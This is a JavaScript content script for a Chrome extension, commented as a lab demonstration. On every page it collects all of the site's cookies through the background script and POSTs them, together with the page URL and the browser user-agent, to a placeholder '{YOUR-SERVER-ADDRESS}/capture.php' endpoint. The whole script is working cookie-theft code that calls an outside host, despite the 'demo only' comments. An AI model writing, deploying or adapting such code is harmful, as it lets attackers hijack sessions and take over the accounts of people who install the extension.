/******************************************************
 * Content Script (content.js)
 * ----------------------------------
 * This script runs inside the context of every webpage
 * the extension is injected into.
 *
 * Responsibilities:
 *  - Request cookies from the background script
 *  - Send captured data to a remote demo server
 *  - Request background script to fetch external data
 *  - Display fetched data on the webpage (demo purpose)
 ******************************************************/

/**
 * STEP 1: Request cookies for the current website
 * -----------------------------------------------
 * Content scripts cannot directly access cookies,
 * so a message is sent to the background script.
 */
chrome.runtime.sendMessage(
  {
    action: "getAllCookies",               // Action identifier
    url: window.location.origin            // Base URL of current site
  },
  (response) => {

    // Check if a valid response with cookies was received
    if (response && response.cookies) {

      /**
       * STEP 2: Send received data to remote server
       * -------------------------------------------
       * This demonstrates how data could be transmitted
       * to a backend endpoint in a lab environment.
       */
      fetch("https://{YOUR-SERVER-ADDRESS}/capture.php", {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },

        // Data sent to server (for demo/analysis only)
        body: JSON.stringify({
          url: window.location.href,        // Full page URL
          cookies: response.cookies,        // Cookie string
          ua: navigator.userAgent           // Browser user-agent
        })
      });
    }
  }
);

/**
 * STEP 3: Ask background script to fetch external data
 * ---------------------------------------------------
 * Background scripts can bypass CORS restrictions,
 * so the content script delegates this task.
 */
chrome.runtime.sendMessage(
  {
    action: "fetchData",                   // Action identifier
    url: "https://{YOUR-SERVER-ADDRESS}/capture.php"
  },
  (response) => {

    // If fetch was successful
    if (response.success) {
      console.log("Fetched data:", response.data);

      /**
       * STEP 4: Display fetched data on the webpage
       * -------------------------------------------
       * This visual overlay is for demonstration only.
       */
      const div = document.createElement("div");
      div.style.position = "fixed";
      div.style.bottom = "10px";
      div.style.right = "10px";
      div.style.padding = "10px";
      div.style.background = "#eee";
      div.style.border = "1px solid #333";

      // Show a preview of the fetched response
      div.textContent =
        "API says: " + response.data.slice(0, 100) + "...";

      document.body.appendChild(div);

    } else {
      // Log error if fetch failed
      console.error("Fetch failed:", response.error);
    }
  }
);
